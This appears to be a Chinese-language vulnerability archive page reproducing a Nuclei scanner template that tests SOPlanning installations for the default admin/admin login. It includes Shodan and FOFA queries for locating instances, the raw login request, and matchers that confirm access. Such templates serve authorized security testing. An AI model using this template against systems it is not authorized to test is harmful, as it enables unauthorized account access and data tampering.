---
title: 'soplanning-default-login: SOPlanning - Default Login'
cve: ''
severity: 高危
type: ''
vendor: soplanning
product: soplanning-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/soplanning/soplanning-default-login.yaml
biupoc_url: https://poc.biu.life/ti/3x_sXFxnAorVbPOM2C1-DfNEcAikhVR3_DG1dWfE-WK-yMZhQfqS8_JtoPBH2kMGbAXaKYvuXXjJ69oOEZ7L1g
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/soplanning/soplanning-default-login.yaml
- https://s4e.io/tools/soplanning-default-login-scanner
- https://forum.soplanning.org/viewtopic.php?t=1534
- https://www.soplanning.org/en/online-demo/
- https://www.exploit-db.com/exploits/37604
- https://medium.com/@abyssal_bloom/proving-grounds-bitforge-walkthrough-oscp-9aeb4fed4080
- https://routezero.security/2025/01/31/proving-grounds-practice-bitforge-walkthrough/
- https://www.howtoforge.com/tutorial/how-to-install-soplanning-on-ubuntu/
- https://github.com/Worteks/soplanning/blob/master/README.txt
- https://www.soplanning.org/en/help-users-management/
---

# soplanning-default-login: SOPlanning - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3x_sXFxnAorVbPOM2C1-DfNEcAikhVR3_DG1dWfE-WK-yMZhQfqS8_JtoPBH2kMGbAXaKYvuXXjJ69oOEZ7L1g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：soplanning-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SOPlanning contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: soplanning-default-login

info:
  name: SOPlanning - Default Login
  author: s4e-io
  severity: high
  description: |
    SOPlanning contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.soplanning.org/en/
  metadata:
    verified: true
    max-request: 1
    vendor: soplanning
    product: soplanning
    shodan-query:
      - html:"soplanning"
      - http.html:"soplanning"
    fofa-query: body="soplanning"
  tags: soplanning,default-login,vuln

http:
  - raw:
      - |
        POST /process/login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        login={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    host-redirects: true
    max-redirects: 2
    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'title="Logout"'
          - 'title="Modify my profile"'
          - "Settings"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402203ea10ee3d655eb2af573f0dc0170f6afda9136c8c5a9738f101516ed8ec4e3ed02205720293e35940f13fd7083c8df5d9a810bc35f66176c41aec69f62f8ceaf2e95:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_soplanning-default-login-soplanning-default-login.yaml`](../../pocs/2025/2025_soplanning-default-login-soplanning-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/soplanning/soplanning-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/soplanning/soplanning-default-login.yaml
- https://s4e.io/tools/soplanning-default-login-scanner
- https://forum.soplanning.org/viewtopic.php?t=1534
- https://www.soplanning.org/en/online-demo/
- https://www.exploit-db.com/exploits/37604
- https://medium.com/@abyssal_bloom/proving-grounds-bitforge-walkthrough-oscp-9aeb4fed4080
- https://routezero.security/2025/01/31/proving-grounds-practice-bitforge-walkthrough/
- https://www.howtoforge.com/tutorial/how-to-install-soplanning-on-ubuntu/
- https://github.com/Worteks/soplanning/blob/master/README.txt
- https://www.soplanning.org/en/help-users-management/
